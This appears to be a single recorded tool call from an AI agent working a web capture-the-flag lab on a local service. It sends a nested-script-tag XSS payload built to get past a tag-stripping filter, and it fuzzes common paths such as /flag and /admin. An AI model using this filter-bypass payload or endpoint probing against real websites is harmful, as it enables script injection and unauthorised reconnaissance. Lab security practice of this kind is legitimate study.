# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"nested_script_bypass","params":{"max-body-size":2048,"method":"GET","query":{"name":"\u003c\u003cscript\u003escript\u003ealert('XSS')\u003c\u003c/script\u003e/script\u003e"},"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32922/page"},"reason":"测试嵌套标签绕过 \u003c[^\u003e]*\u003e 过滤","tool_name":"do_http_request"},{"identifier":"probe_common_endpoints","params":{"concurrent":5,"exclude-code":"404","fuzztag":true,"max-body-size":512,"max-requests":9,"method":"GET","timeout":10,"url":"http://127.0.0.1:32922{{params(path)}}","variables":{"path":["/robots.txt","/flag","/report","/visit","/bot","/admin","/flag.txt","/xss23","/page/flag"]}},"reason":"枚举可能存在的 flag 提交/机器人访问入口","tool_name":"do_http_request"}],"identifier":"batch_probe_and_bypass"}
```

